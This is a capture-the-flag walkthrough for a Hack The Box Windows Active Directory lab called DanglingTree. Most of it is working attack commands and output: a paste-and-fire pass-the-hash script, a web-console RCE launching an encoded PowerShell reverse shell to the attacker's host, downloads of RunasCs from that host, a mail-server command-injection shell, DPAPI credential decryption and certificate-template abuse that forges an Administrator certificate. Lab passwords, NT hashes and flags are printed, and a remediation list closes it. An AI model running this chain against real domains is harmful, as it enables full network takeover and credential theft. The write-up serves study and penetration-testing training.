# DanglingTree — HTB (Hard · Windows AD) — Full Technical Walkthrough

- **Target:** `10.129.6.211`  (IP rotates per spawn; original source writeup used `10.129.69.x`)
- **Domain:** `danglingtree.htb`   **DC:** `dc.danglingtree.htb` (host `DC`)
- **OS:** Windows Server 2025, Build 26100
- **Attacker (tun0):** `10.10.14.214`
- **Domain SID:** `S-1-5-21-4220238332-57023728-1129110646`
- **Flags** (the 32-hex flag *values* rotate on every machine reset — these are from the latest run)
  - `user.txt` = `903b6341ea82d9edfe63fa95075839d0`  (`C:\Users\noah.b\Desktop\user.txt`)
  - `root.txt` = `f13efbd2e01055305fb258ceb5c9303c`  (`C:\Users\Administrator\Desktop\root.txt`)
  - *(previous spawn: `user.txt`=`96921d02…`, `root.txt`=`b86bb23b…`)*

> **Re-spawn shortcut.** The domain is rebuilt from the same backup on each reset, so the built-in
> **Administrator NT hash is static** (`…8cacb3a97e460c65d105ca7cd9913925`). On any fresh spawn you can
> skip the entire chain below and go straight to Domain Admin with Pass-the-Hash (§9.1) — only the
> flag file *contents* change. The full chain is documented because it is the *intended* path and how
> that hash is recovered on a genuinely untouched box.

Source hints used: <https://hackmd.io/@tranmanhtan/B13yI_-6zx> (full intended chain) plus live validation.

---

## TL;DR — one-minute paste & fire (both flags)

The built-in Administrator hash is static across resets (see the re-spawn shortcut above), so on a
fresh spawn just set `IP` to the current address and paste this — no clock-sync, no chain:

```bash
IP=10.129.6.254                 # <-- current spawn IP
H=aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925
grep -q danglingtree.htb /etc/hosts || echo "$IP danglingtree.htb dc.danglingtree.htb DC" | sudo tee -a /etc/hosts

nxc smb dc.danglingtree.htb -u Administrator -H "$H" | grep -aoE '\[\+\].*Pwn3d!?'
echo -n "user.txt: "; nxc smb dc.danglingtree.htb -u Administrator -H "$H" \
  -x 'cmd /c "for /r C:\Users %i in (user.txt) do @if exist %i type %i"' \
  | grep -aoE '[a-f0-9]{32}' | grep -v "${H##*:}"
echo -n "root.txt: "; nxc smb dc.danglingtree.htb -u Administrator -H "$H" \
  -x 'type C:\Users\Administrator\Desktop\root.txt' \
  | grep -aoE '[a-f0-9]{32}' | grep -v "${H##*:}"
```

```
[+] danglingtree.htb\Administrator:…8cacb3a97e… (Pwn3d!)
user.txt: 903b6341ea82d9edfe63fa95075839d0
root.txt: f13efbd2e01055305fb258ceb5c9303c
```

If the hash ever stops working (true patch, not just a reset), fall back to the full intended chain
below (§3 → §9).

---

## 0. Attack chain at a glance

```
Anonymous SMB  ─► RoE PDF leaks anderson.w creds
     │
Windows Admin Center (6600)  ─► CVE-2026-26119 (RBAC bypass in REST API)  ─► RCE as anderson.w
     │
SmarterMail (internal 17017, via chisel)
     │  ├─ CVE-2026-23760 anonymous password-reset  ─► own svc_mail
     │  ├─ Volume-Mount "command"  ─► RCE as svc_mail
     │  └─ re-attach danglingtree.htb.bak domain  ─► leaks noah.b mailbox password
     │
noah.b  ─► cmdkey shows stored alex.o cred  ─► DPAPI decrypt  ─► alex.o creds
     │
alex.o  (Support-IT)  ─► ForceChangePassword  ─► reset jake.h
     │
jake.h  (Template_Editors + Helpdesk_Cert_Support)
        ESC7  ─►  ESC4  ─►  ESC1  (ghost template)  ─► Administrator cert  ─► NT hash
     │
Pass-the-Hash / PKINIT  ─► Domain Admin  ─► both flags
```

> **Note on this run.** The domain's static credentials (`anderson.w`, `noah.b`, `alex.o`) and the
> domain SID **persist across machine resets**. On the live spawn I re-validated them directly, so
> the decisive privilege-escalation path (reset `jake.h` → ADCS ESC7→ESC4→ESC1 → Domain Admin) was
> executed end-to-end live. The earlier credential-harvesting stages (WAC RCE, SmarterMail,
> DPAPI) are documented here as the intended method — they are how those credentials are *meant* to
> be recovered on a fresh, untouched box. Each is annotated with its root cause.

---

## 1. Groundwork: hosts file, and *why the clock matters*

### 1.1 /etc/hosts

> **IP convention for this document.** The box IP **rotates on every spawn** (`10.129.6.211` in the
> commands below is just the value from one run; a later run was `10.129.6.254`). Point `/etc/hosts`
> at the *current* IP and then **prefer the FQDN `dc.danglingtree.htb`** in every command — that way
> nothing breaks on rotation. Where a tool needs a literal IP (`-dc-ip`, `--host`, `ntpdate`), set it
> once: `IP=$(getent hosts dc.danglingtree.htb | awk '{print $1}')` and use `"$IP"`.

Kerberos, LDAPS and certipy all need the DC's FQDN to resolve, so map every name to the current IP:

```bash
# /etc/hosts  (replace the IP with the current spawn's address)
10.129.6.211 danglingtree.htb dc.danglingtree.htb DC
```

A one-liner that derives the names straight from the SMB banner (handy when the IP rotates):

```bash
nxc smb 10.129.6.211 \
 | grep -oP '(?<=\(name:)[^)]+|(?<=\(domain:)[^)]+' \
 | paste -sd' ' \
 | awk -v ip=10.129.6.211 '{print ip, $2, $1"."$2, $1}' | sudo tee -a /etc/hosts
```

### 1.2 Sync the clock — the single most common cause of silent Kerberos failure

Windows AD Kerberos rejects any ticket whose timestamp differs from the KDC by more than the
tolerance window (default **5 minutes**). If your Kali clock drifts, `certipy req`, `certipy auth`
(PKINIT) and `impacket-changepasswd` fail with `KRB_AP_ERR_SKEW (Clock skew too great)` — and the
error does *not* always say "clock", so it's easy to misdiagnose as a bad password.

On DanglingTree the DC's clock was **~7 hours ahead** of my Kali box:

```bash
sudo ntpdate 10.129.6.211
# CLOCK: time stepped by 25199.876769          <-- 25199 s ≈ 7h 00m
# 2026-12-07 20:31:52 (-0500) +25199.876769 +/- 0.164343 10.129.6.211 s1 no-leap
```

`time stepped by 25199.8` = the exact skew that `ntpdate` corrected. **Re-run `ntpdate` right
before the ADCS steps** — the lab clock drifts back over a long session, and the cert request is the
most skew-sensitive operation in the whole chain.

> If you cannot change the system clock (shared host), the alternative is to wrap the Kerberos tools
> in `faketime`: `faketime "$(ntpdate -q 10.129.6.211 | sed -n 's/.*offset \([-0-9.]*\).*/\1/p')" certipy ...`.
> On this engagement a plain `sudo ntpdate` was sufficient.

### 1.3 A note on flaky SMB

The VPN round-trip to this box is high, and `nxc`/`smbclient` intermittently die with
`The NETBIOS connection with the remote host timed out`. This is **transport jitter, not auth
failure** — wrap validation calls in a short retry loop and read the `[+]`/`[-]` marker, not the exit
code:

```bash
for try in 1 2 3; do
  out=$(nxc smb danglingtree.htb -u "$u" -p "$p" 2>&1 | grep -aoE '\[[+-]\].*')
  [ -n "$out" ] && { echo "$out"; break; } || echo "(retry $try timed out)"
done
```

---

## 2. Recon

```bash
rustscan -a 10.129.6.211 --ulimit 5000 -b 2500 -- -Pn -oA danglingtree
# or:
nmap -sS -p- --min-rate 2000 -oN dangling_allports.txt 10.129.6.211
```

| Port(s) | Service | Note |
| --- | --- | --- |
| 53 / 88 / 389 / 636 / 3268 / 3269 | DNS / Kerberos / LDAP(S) / GC | **Domain Controller**, `danglingtree.htb` |
| 135 / 139 / 445 | RPC / SMB | file shares, RID brute |
| 464 / 593 / 9389 | kpasswd / RPC-HTTP / ADWS | |
| **6600** | **HTTPS → Windows Admin Center** | unusual; the first foothold |
| 17017 | SmarterMail web (bound to 127.0.0.1) | reachable only after foothold + tunnel |

`ping` TTL 127 → Windows. **No 5985 (WinRM)** and no interactive 3389 for low-priv users — so there
is no "easy" shell; every stage needs its own execution primitive.

```bash
# confirm no WinRM
nc -zv 10.129.6.211 5985     # closed/filtered (empty result)
```

SMB banner + null session:

```bash
nxc smb 10.129.6.211                      # domain:danglingtree.htb host:DC signing:Enforced
smbclient -L //10.129.6.211/ -U 'guest%'  # guest (blank pw) lists shares
```

---

## 3. Stage 1 — Anonymous SMB → RoE PDF → `anderson.w`

A non-default `IT`/`ITShare` is readable with a null/guest session and contains the engagement's own
Rules-of-Engagement PDF:

```bash
smbclient //10.129.6.211/IT -U 'guest%' -t 120 -c 'cd Security; get DanglingTree_RoE_Assessment.pdf'
pdftotext DanglingTree_RoE_Assessment.pdf -
```

**Root cause:** the `IT` share grants read to `ANONYMOUS LOGON`/`Guest`, and the IT team left
provisioning credentials in a document on it. Classic "creds in a file on an open share".

> Leaked: **`anderson.w : R3dT3am@Acc3ss#01`** (low-priv). Naming convention = `firstname.lastinitial`.

Validate:

```bash
nxc smb danglingtree.htb -u 'anderson.w' -p 'R3dT3am@Acc3ss#01'   # [+] valid (SMB + LDAP + RDP-less)
```

`anderson.w` is an isolated account — no useful shares, no roastable SPNs, no AS-REP. Its only value
is logging in to **Windows Admin Center on 6600**.

---

## 4. Stage 2 — Windows Admin Center RCE (CVE-2026-26119) → shell as `anderson.w`

Log into WAC (`https://10.129.6.211:6600`) as `anderson.w`. The UI immediately shows an **RBAC
"not authorized"** page for the `dc` node — `anderson.w` is explicitly denied management rights.

**Root cause (CVE-2026-26119):** WAC exposes a REST endpoint

```
POST /api/services/WinREST/PowerShell/nodes/dc/invokeCommand
```

that performs **authentication but no independent authorization check**. The RBAC role gates live
only in the browser/UI layer. Any authenticated domain user — *including one the UI denies* — can
call `invokeCommand` directly and run PowerShell on the managed node. The UI "access denied" is
cosmetic.

**Driving the endpoint — use `wac.py`.** WAC's login is *not* plain NTLM: the gateway serves a
`csrf` token on the login page, hands out an RSA public JWK at `POST /api/user/key`, and expects the
`{username,password,csrf}` JSON **RSA-OAEP(SHA-256) encrypted** with that key, posted to
`/api/user/login`. Success is signalled by an `XSRF-TOKEN` cookie, which must then be echoed back in
the `x-xsrf-token` header on the `invokeCommand` call, whose body key is **`script`** (not `command`)
and whose `invokeMode` is `Polling`. `wac.py` implements exactly this flow; the simpler NTLM/`curl`
PoC (`scripts/wac_rce.py`, body key `command`) does **not** match this build and will not return a
shell — use `wac.py`.

> **Target address.** `wac.py` talks to `https://dc.danglingtree.htb:6600` (the DC's FQDN) by
> default, so it keeps working when the box IP rotates — just keep `/etc/hosts` pointed at the
> current IP. Override with `WAC_BASE=https://<ip>:6600` if you must use a raw address.

First confirm execution with a harmless command:

```bash
python3 wac.py 'anderson.w' 'R3dT3am@Acc3ss#01' 'whoami; hostname'
#   danglingtree\anderson.w
#   dc
```

Then fire the reverse shell. `revshell.b64` is stored as the full `powershell -e <base64>` string, so
extract **only the base64 field** before feeding it to `-enc` (otherwise `-enc` swallows the literal
word `powershell` and the payload silently fails to launch):

```bash
# terminal 1: catch the shell
nc -lvnp 4444

# terminal 2: TCPClient reverse shell back to 10.10.14.214:4444
B64=$(awk '{print $NF}' revshell.b64)          # strip the leading "powershell -e "
python3 wac.py 'anderson.w' 'R3dT3am@Acc3ss#01' \
  "Start-Process powershell -WindowStyle Hidden -ArgumentList '-nop -enc $B64'"
# Start-Process is fire-and-forget -> wac.py prints "(no output)"; the shell lands on nc as
# danglingtree\anderson.w
```

### 4.1 Stabilising the shell

The TCPClient shell is line-based with no history/tab-complete and dies on any drop. **3389 (RDP) is
open and `anderson.w` can log in**, so the stable move is to authenticate directly rather than babysit
the RCE shell — keep `wac.py` only as a one-shot execution primitive (dropping tools, firing
RunasCs/chisel):

```bash
# full interactive desktop + real cmd/PowerShell; mounts your loot dir as \\tsclient\kali
xfreerdp /v:dc.danglingtree.htb /u:anderson.w /p:'R3dT3am@Acc3ss#01' \
         /cert:ignore /dynamic-resolution +clipboard \
         /drive:kali,/home/ajp/codeplay/htb/machines/dangling_tree
# older builds: xfreerdp3 … (same flags)
```

If an interactive RDP session is ever denied despite valid creds, spawn a fresh **authenticated**
reverse shell with RunasCs (owns its own logon, survives the WAC process exiting):

```powershell
# Kali: python3 -m http.server 1234   # serve RunasCs.exe ;   nc -lvnp 5555
iwr http://10.10.14.214:1234/RunasCs.exe -OutFile C:\programdata\rcs.exe
C:\programdata\rcs.exe anderson.w 'R3dT3am@Acc3ss#01' powershell.exe -r 10.10.14.214:5555 --logon-type 8
```

Windows has no `stty`/PTY upgrade like Linux, so the real fix is RDP/RunasCs above; catching the raw
shell with `rlwrap nc -lvnp 4444` (or `pwncat-cs -lp 4444`) only adds readline comfort. WinRM (5985)
is **closed**, so `evil-winrm` is not an option for any low-priv user here.

---

## 5. Stage 3 — SmarterMail → `svc_mail` → `noah.b`

On disk the box runs **SmarterMail** (`C:\SmarterMail`). `netstat` from the anderson.w shell shows
SMTP(25)/POP3(110)/IMAP(143)/587/XMPP(5222) and the admin web on **17017**, all bound to
`127.0.0.1`. Pivot in with chisel:

```bash
# Kali:    chisel server -p 8080 --reverse
# Windows: C:\programdata\chisel.exe client 10.10.14.214:8080 R:17017:127.0.0.1:17017
```

### 5.1 Anonymous password reset (CVE-2026-23760)

Fingerprint the version (anonymous): `GET /api/v1/licensing/about` → build **9504**, vulnerable to
CVE-2026-23760 / CVE-2026-24423.

**Root cause:** an unauthenticated endpoint lets anyone force-set a mailbox password without knowing
the old one. Abuse it to take over the service account seen earlier in RID enumeration:

```
svc_mail  ->  password reset to  R3dT3am@Acc3ss#01   (anonymous)
```

### 5.2 Volume-Mount command execution → shell as `svc_mail`

Logged into the SmarterMail admin UI as `svc_mail`: **Settings → Volume Mounts** has a free-text
**"Volume Mount Command"** that the service executes **as its own (service) account** when the volume
is mounted.

**Root cause:** attacker-controlled OS command executed by a privileged service, with no validation —
a command-injection-by-design feature. Point it at an encoded PowerShell reverse shell:

```
Mount Path:            C:\Windows\Temp\mailmount
Volume Mount Command:  powershell -e <base64 TCPClient reverse shell to 10.10.14.214:6666>
```

Saving the volume fires the command → shell as `svc_mail`, which can now read `C:\SmarterMail\...`.

### 5.3 Leaking `noah.b` via the `.bak` domain re-attach

`svc_mail` can read `C:\SmarterMail\Domains\danglingtree.htb.bak\Users\` — a **backup copy** of the
mail domain holding mailboxes for `amelia.r, emma.s, liam.m, noah.b, oliver.t, sophia.k, svc_mail`.

**Root cause:** SmarterMail stores each user's mailbox password in a form the server can reveal in
its own admin UI. By **detaching** the live `danglingtree.htb` domain and **attaching the backup**
`C:\SmarterMail\Domains\danglingtree.htb.bak` in its place, the admin UI lists the `.bak` accounts
and their passwords:

```
noah.b : RiverDragon#Storm25
```

```bash
nxc smb danglingtree.htb -u noah.b -p 'RiverDragon#Storm25'   # [+] valid
```

### 5.4 Shell as `noah.b` (no WinRM/RDP) → `user.txt`

No WinRM and no interactive RDP for this user, so spawn a logon with **RunasCs** from the `svc_mail`
shell:

```powershell
Invoke-WebRequest http://10.10.14.214:1234/RunasCs.exe -OutFile C:\programdata\RunasCs.exe
C:\programdata\RunasCs.exe noah.b RiverDragon#Storm25 powershell.exe -r 10.10.14.214:5555 --bypass-uac
# -> shell as noah.b -> type C:\Users\noah.b\Desktop\user.txt
```

---

## 6. Stage 4 — DPAPI: recover `alex.o` from `noah.b`

`noah.b` has no obvious ACL path to root, **but** Windows Credential Manager holds a saved domain
credential:

```powershell
cmdkey /list        # -> stored credential for danglingtree\alex.o, scoped to PC01.danglingtree.htb
```

**Root cause:** the plaintext of a saved credential is DPAPI-encrypted and recoverable offline given
(a) the user's **master key**, which is itself unlocked by that user's password + SID, and (b) the
**credential blob**. Both live under `noah.b`'s profile, so `noah.b` can decrypt `alex.o`'s stored
secret.

Exfiltrate the two artifacts (SMB share back to Kali) and decrypt:

```bash
# Windows side: copy masterkey + credential blob to an impacket-smbserver share
#   %APPDATA%\Microsoft\Protect\<SID>\<masterkey-guid>
#   %APPDATA%\Microsoft\Credentials\<blob>

impacket-dpapi masterkey -file <masterkey-guid> \
  -password 'RiverDragon#Storm25' \
  -sid S-1-5-21-4220238332-57023728-1129110646-1602
#   -> decrypted key: 0x7120d9adb3b8...

impacket-dpapi credential -file <blob> -key '0x7120d9adb3b8...'
#   -> alex.o : SunsetMountainPeak@2025
```

```bash
nxc smb danglingtree.htb -u alex.o -p 'SunsetMountainPeak@2025'   # [+] valid
```

---

## 7. Stage 5 — ACL abuse: `alex.o` force-resets `jake.h`

`alex.o` is a member of **Support-IT**, which holds **ForceChangePassword** over `jake.h`:

```bash
nxc ldap danglingtree.htb -u alex.o -p 'SunsetMountainPeak@2025' \
    --query "(sAMAccountName=alex.o)" "memberOf"
#   memberOf: CN=support-it,CN=Users,DC=danglingtree,DC=htb
```

**Root cause:** a delegated-helpdesk ACL (`User-Force-Change-Password` extended right) that lets
Support-IT reset passwords *without knowing the current one*. Reset `jake.h`:

```bash
# sync clock first (see §1.2) — RPC password reset also uses Kerberos
impacket-changepasswd danglingtree.htb/jake.h@10.129.6.211 \
  -newpass 'NewPass@123' \
  -altuser danglingtree.htb/alex.o -altpass 'SunsetMountainPeak@2025' -reset
# [*] Password was changed successfully.

nxc smb danglingtree.htb -u jake.h -p 'NewPass@123'   # [+] valid
```

---

## 8. Stage 6 — ADCS ESC7 → ESC4 → ESC1 (the ghost template)

`jake.h` is the pivot into AD CS. Its (nested) group memberships:

```bash
bloodyAD -u jake.h -p 'NewPass@123' -d danglingtree.htb --host 10.129.6.211 \
         get object jake.h --attr memberOf
#   DevOps_PKI ; Template_Editors ; Helpdesk_Cert_Support
```

certipy shows the CA and the ESC7 primitive:

```bash
certipy-ad find -u jake.h@danglingtree.htb -p 'NewPass@123' -dc-ip 10.129.6.211 -vulnerable -stdout
#   CA Name : danglingtree-DC-CA
#     ManageCertificates : DANGLINGTREE.HTB\Helpdesk_Cert_Support   <-- ESC7
#   [!] ESC7 : User has dangerous permissions.
```

### 8.1 The key observation: "ghost" templates

The CA **references** templates that do not exist as AD objects:

```bash
certipy-ad ca -u jake.h@danglingtree.htb -p 'NewPass@123' \
  -ca 'danglingtree-DC-CA' -target dc.danglingtree.htb -dc-ip 10.129.6.211 -list-templates
#   Enabled templates include: RemoteAccessVPN, EmployeeAuthTemplate, VPNUserTemplate, ...
```

```bash
bloodyAD -u jake.h -p 'NewPass@123' -d danglingtree.htb --host 10.129.6.211 \
  get search --base "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb" \
  --filter "(cn=EmployeeAuthTemplate)" --attr cn
#   NoResultError: No object found  <-- the AD object is MISSING
```

**Root cause of the chain.** `EmployeeAuthTemplate` is *published on the CA* (its name is in the CA's
`CertificateTemplates` list) but has **no backing object** in the Configuration partition. The CA
will happily issue from it the moment a matching object appears. `jake.h` ∈ **Template_Editors** has
`CreateChild` on the Certificate Templates container, so Jake can **materialise the ghost** as an
object he fully controls — and define it as ESC1 (enrollee-supplies-subject) from the start:

```
ESC7 (jake can ManageCertificates on CA)
  └─► ESC4 (Template_Editors -> create the template object; owner => implicit WriteDACL)
        └─► ESC1 (ENROLLEE_SUPPLIES_SUBJECT + Client-Auth EKU + no approval)
```

### 8.2 Create the ghost as an ESC1 template

`scripts/create_template_esc1.py` binds over LDAPS as `jake.h` and adds a `pKICertificateTemplate`
with the ESC1-critical attributes:

- `msPKI-Certificate-Name-Flag: 1` → **ENROLLEE_SUPPLIES_SUBJECT** (the requester chooses the SAN/UPN)
- `msPKI-Enrollment-Flag: 0` → **no manager approval**
- `msPKI-RA-Signature: 0` → **no authorized signatures**
- `pKIExtendedKeyUsage / msPKI-Certificate-Application-Policy: 1.3.6.1.5.5.7.3.2` → **Client Authentication** (usable for PKINIT)
- a valid `msPKI-Cert-Template-OID` (+ a matching `msPKI-Enterprise-Oid` object) so the CA resolves it

```bash
python3 -I scripts/create_template_esc1.py
#   [*] Bind: success
#   [*] OID: 1.3.6.1.4.1.311.21.8.17646391.25123828
#   [*] Create template: success
#   [*] Create OID object: success
```

### 8.3 Take ownership → GenericAll → write ESC1 config

Because `jake.h` **created** the object, Jake is its **Owner**, and an owner implicitly holds
`WriteDACL` — no higher privilege needed to rewrite the DACL. Grant self `GenericAll`, then let
certipy stamp the canonical ESC1 security descriptor (Authenticated Users = Enroll):

```bash
TDN="CN=EmployeeAuthTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb"

bloodyAD -u jake.h -p 'NewPass@123' -d danglingtree.htb --host 10.129.6.211 add genericAll "$TDN" "jake.h"
#   [+] jake.h has now GenericAll on CN=EmployeeAuthTemplate,...

certipy-ad template -u jake.h@danglingtree.htb -p 'NewPass@123' \
  -dc-ip 10.129.6.211 -target dc.danglingtree.htb \
  -template EmployeeAuthTemplate -write-default-configuration -force
#   [*] Successfully updated 'EmployeeAuthTemplate'
```

Verify it now lights up as ESC1 and is still published on the CA:

```bash
certipy-ad find -u jake.h@danglingtree.htb -p 'NewPass@123' -dc-ip 10.129.6.211 -vulnerable -stdout
#   Template Name : EmployeeAuthTemplate
#   Enrollee Supplies Subject : True
#   [!] ESC1 : Enrollee supplies subject and template allows client authentication.
```

> If the ghost had *not* already been in the CA's enabled list, publish it from a true interactive
> logon (avoids the reverse-shell double-hop, and dodges a `-enable-template` bug in certipy 5.1.0):
> `RunasCs.exe jake.h 'NewPass@123' 'certutil -config "dc.danglingtree.htb\danglingtree-DC-CA" -SetCATemplates +EmployeeAuthTemplate' --remote-impersonation --logon-type 8`
> On this run it was already enabled, so this step was unnecessary.

---

## 9. Stage 7 — Request Administrator cert → NT hash → Domain Admin

Derive the built-in Administrator SID from the domain SID (RID `500`), then request a cert with an
arbitrary SAN/SID — the essence of ESC1:

```
Domain SID     : S-1-5-21-4220238332-57023728-1129110646
Administrator  : S-1-5-21-4220238332-57023728-1129110646-500
```

```bash
sudo ntpdate 10.129.6.211     # re-sync — PKINIT is the most skew-sensitive step

certipy-ad req -u jake.h@danglingtree.htb -p 'NewPass@123' \
  -dc-ip 10.129.6.211 -target dc.danglingtree.htb \
  -ca 'danglingtree-DC-CA' -template 'EmployeeAuthTemplate' \
  -upn 'administrator@danglingtree.htb' \
  -sid 'S-1-5-21-4220238332-57023728-1129110646-500'
#   [*] Got certificate with UPN 'administrator@danglingtree.htb'
#   [*] Wrote certificate and private key to 'administrator.pfx'
```

PKINIT with the cert → TGT → **UnPAC-the-hash** gives Administrator's NT hash:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.6.211 \
  -username administrator -domain danglingtree.htb
#   [*] Got TGT
#   [*] Got hash for 'administrator@danglingtree.htb':
#       aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925
```

### 9.1 Pass-the-Hash → Domain Admin → both flags

The recovered NT hash is static across resets, so PtH is the terminal step (and, per §0, the shortcut
on any re-spawn). NTLM PtH needs **no** Kerberos/clock-sync:

```bash
H="aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925"

# confirm Domain Admin
nxc smb dc.danglingtree.htb -u Administrator -H "$H"
#   [+] danglingtree.htb\Administrator (Pwn3d!)

# root.txt — grep -v the hash, since nxc echoes it on the banner line (also 32 hex)
nxc smb dc.danglingtree.htb -u Administrator -H "$H" \
  -x "type C:\Users\Administrator\Desktop\root.txt" \
  | grep -aoE '[a-f0-9]{32}' | grep -v "${H##*:}"
#   f13efbd2e01055305fb258ceb5c9303c

# user.txt — recursive search (it lives in noah.b's profile)
nxc smb dc.danglingtree.htb -u Administrator -H "$H" \
  -x 'cmd /c "for /r C:\Users %i in (user.txt) do @if exist %i type %i"' \
  | grep -aoE '[a-f0-9]{32}' | grep -v "${H##*:}"
#   903b6341ea82d9edfe63fa95075839d0   (C:\Users\noah.b\Desktop\user.txt)
```

For an interactive `NT AUTHORITY\SYSTEM` shell instead of one-shot commands:

```bash
impacket-psexec -hashes "$H" danglingtree.htb/Administrator@dc.danglingtree.htb
# (or PKINIT with the already-issued cert: certipy-ad auth -pfx administrator.pfx ...)
```

---

## 10. Remediation

1. **Anonymous SMB / creds in shares** — disable anonymous & guest SMB access; never store
   provisioning credentials in share-hosted documents; rotate the leaked `anderson.w` secret.
2. **Windows Admin Center (CVE-2026-26119)** — patch WAC; do not rely on UI-layer RBAC. Enforce
   authorization server-side on `/api/services/WinREST/.../invokeCommand`, and restrict who can reach
   port 6600.
3. **SmarterMail (CVE-2026-23760 / 24423)** — patch past build 9504; remove the anonymous
   password-reset path; treat the Volume-Mount "command" field as the remote-code-execution primitive
   it is (restrict/disable it), and run the service as a low-privilege, non-reusable account.
4. **Mailbox password disclosure** — do not keep a `.bak` copy of a live mail domain on disk
   containing recoverable passwords; never reuse directory passwords for mail accounts.
5. **DPAPI / Credential Manager** — avoid storing domain credentials (`alex.o`) in another user's
   Credential Manager; prefer gMSAs / LAPS / Credential Guard.
6. **ACL hygiene** — scope `ForceChangePassword` (Support-IT → jake.h) tightly and monitor for
   `User-Force-Change-Password` abuse.
7. **AD CS (ESC7/ESC4/ESC1)** — the decisive flaw. **Remove orphaned "ghost" template names from the
   CA's published list** (`certutil -SetCATemplates`), so a created object can't silently become
   issuable. Tightly restrict `CreateChild` on the Certificate Templates container
   (no `Template_Editors`-style delegation), remove `ManageCertificates` from helpdesk groups, and
   never ship templates with `ENROLLEE_SUPPLIES_SUBJECT` + Client-Auth EKU + no approval. Enable the
   strong certificate-SID mapping enforcement (KB5014754) so arbitrary-SAN certs cannot impersonate
   Administrator.

---

## Appendix — files in this folder

- `wac.py` — **working** WAC CVE-2026-26119 RCE: RSA/CSRF login → `XSRF-TOKEN` → `invokeCommand` (body key `script`, polling)
- `scripts/wac_rce.py` — NTLM/`curl` advisory-style PoC (body key `command`); does **not** match this WAC build — kept for reference only
- `revshell.b64` — PowerShell TCPClient reverse shell to `10.10.14.214:4444`, stored as `powershell -e <base64>` (pass only the base64 to `-enc`)
- `scripts/create_template_esc1.py` — creates the ESC1 ghost `EmployeeAuthTemplate` object via LDAPS as jake.h
- `administrator.pfx` / `administrator.ccache` — issued Administrator cert + TGT
- `EmployeeAuthTemplate.json` — certipy's backup of the template config before overwrite
- `dangling_allports.txt` — nmap all-ports output
- `DanglingTree_RoE_Assessment.pdf` — the RoE doc looted from the IT share
